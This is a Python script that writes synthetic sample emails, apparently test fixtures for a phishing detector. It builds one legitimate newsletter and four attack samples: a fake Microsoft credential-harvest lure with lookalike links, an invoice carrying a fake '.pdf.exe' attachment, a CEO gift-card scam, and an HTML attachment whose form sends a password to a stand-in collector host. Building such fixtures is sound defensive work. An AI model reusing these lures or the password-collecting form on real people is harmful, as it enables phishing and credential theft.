"""Regenerate the synthetic sample emails in this folder.

All samples are fabricated for testing. Domains use the reserved
``.example`` TLD or obviously fictional names; attachments are inert
placeholder bytes, not malware.

    python samples/generate_samples.py
"""

from __future__ import annotations

from email.message import EmailMessage
from pathlib import Path

HERE = Path(__file__).parent


def base(subject, from_, to, date, msgid, received_ip, auth, reply_to=None, return_path=None):
    m = EmailMessage()
    m["Return-Path"] = return_path or from_.split("<")[-1].rstrip(">")
    m["Received"] = (
        f"from mail.sender.example (mail.sender.example [{received_ip}]) by mx.northwind.example "
        f"with ESMTPS id 4X2k9; {date}"
    )
    m["Authentication-Results"] = f"mx.northwind.example; {auth}"
    m["From"] = from_
    if reply_to:
        m["Reply-To"] = reply_to
    m["To"] = to
    m["Subject"] = subject
    m["Date"] = date
    m["Message-ID"] = msgid
    return m


def legit_newsletter():
    m = base(
        "Your December product update",
        "Contoso Updates <news@contoso.example>",
        "edwin@northwind.example",
        "Mon, 07 Dec 2026 09:00:00 +0000",
        "<news-20261207@contoso.example>",
        "209.85.220.41",
        "spf=pass smtp.mailfrom=contoso.example; dkim=pass header.d=contoso.example; dmarc=pass header.from=contoso.example",
    )
    m.set_content("Hi Edwin,\n\nHere is what's new this month: faster exports and a new reporting view.\n\nRead more: https://www.contoso.example/blog/december-update\n\nThe Contoso team")
    m.add_alternative(
        "<p>Hi Edwin,</p><p>Here is what's new this month: faster exports and a new reporting view.</p>"
        '<p><a href="https://www.contoso.example/blog/december-update">Read the full update</a></p><p>The Contoso team</p>',
        subtype="html",
    )
    return m


def credential_harvest():
    m = base(
        "Action required: unusual sign-in activity on your account",
        "Microsoft 365 Security <no-reply@m365-alerts.example>",
        "edwin@northwind.example",
        "Tue, 08 Dec 2026 06:41:12 +0000",
        "<a8f2c1@m365-alerts.example>",
        "185.220.101.47",
        "spf=softfail smtp.mailfrom=m365-alerts.example; dkim=none; dmarc=fail header.from=m365-alerts.example",
        reply_to="helpdesk-verify@freemail.example",
    )
    m.set_content(
        "We detected unusual activity on your account. Your account will be suspended within 24 hours "
        "unless you verify your account immediately.\n\nSign in here: http://198.18.0.77/owa/login.php\n"
    )
    m.add_alternative(
        "<p>We detected <b>unusual activity</b> on your account.</p>"
        "<p>Your account will be suspended within 24 hours unless you verify your account immediately.</p>"
        '<p><a href="http://login.microsoftonline.com.session-check.account-verify.example/auth">'
        "https://login.microsoftonline.com</a></p>"
        '<p>Or use the backup link: <a href="https://bit.ly/3xVerify">Confirm your identity</a></p>',
        subtype="html",
    )
    return m


def invoice_malware():
    m = base(
        "Overdue invoice INV-20931 - final notice",
        "Accounts Payable <ap@supplier-billing.example>",
        "finance@northwind.example",
        "Wed, 09 Dec 2026 14:03:55 +0000",
        "<inv20931@supplier-billing.example>",
        "45.142.212.61",
        "spf=fail smtp.mailfrom=supplier-billing.example; dkim=fail header.d=supplier-billing.example; dmarc=fail",
        return_path="bounce@bulk-sender.example",
    )
    m.set_content("Please find attached the overdue invoice. Payment is required immediately to avoid service interruption.")
    m.add_attachment(b"MZ-placeholder-not-a-real-executable", maintype="application", subtype="octet-stream", filename="INV-20931.pdf.exe")
    return m


def bec_gift_cards():
    m = base(
        "Quick favour - are you at your desk?",
        '"Sarah Mitchell (CEO) sarah.mitchell@northwind.example" <sarah.mitchell.ceo@freemail.example>',
        "edwin@northwind.example",
        "Thu, 10 Dec 2026 16:22:03 +0000",
        "<bec-77@freemail.example>",
        "102.89.34.11",
        "spf=pass smtp.mailfrom=freemail.example; dkim=pass header.d=freemail.example; dmarc=pass header.from=freemail.example",
    )
    m.set_content(
        "Hi, I'm in a meeting and need you to buy 5 Apple gift card vouchers for a client urgently. "
        "Send me the codes immediately and I'll arrange the payment refund later. Keep this between us."
    )
    return m


def html_attachment():
    m = base(
        "DocuSign: Please review and sign - Q4 Contract",
        "DocuSign via Signing Service <sign@esign-notify.example>",
        "edwin@northwind.example",
        "Fri, 11 Dec 2026 11:15:40 +0000",
        "<ds-5521@esign-notify.example>",
        "91.92.240.15",
        "spf=pass smtp.mailfrom=esign-notify.example; dkim=pass header.d=mailer-relay.example; dmarc=none",
    )
    m.set_content("You have a document waiting. Open the attached secure document and log in with your email password to view it.")
    m.add_attachment(
        b"<html><body><form action='https://collector.example/p'><input name=pw type=password></form></body></html>",
        maintype="text", subtype="html", filename="Q4_Contract_Secure.html",
    )
    return m


SAMPLES = {
    "legit_newsletter.eml": legit_newsletter,
    "credential_harvest.eml": credential_harvest,
    "invoice_malware.eml": invoice_malware,
    "bec_gift_cards.eml": bec_gift_cards,
    "html_attachment.eml": html_attachment,
}

if __name__ == "__main__":
    for name, build in SAMPLES.items():
        (HERE / name).write_bytes(bytes(build()))
        print("wrote", name)
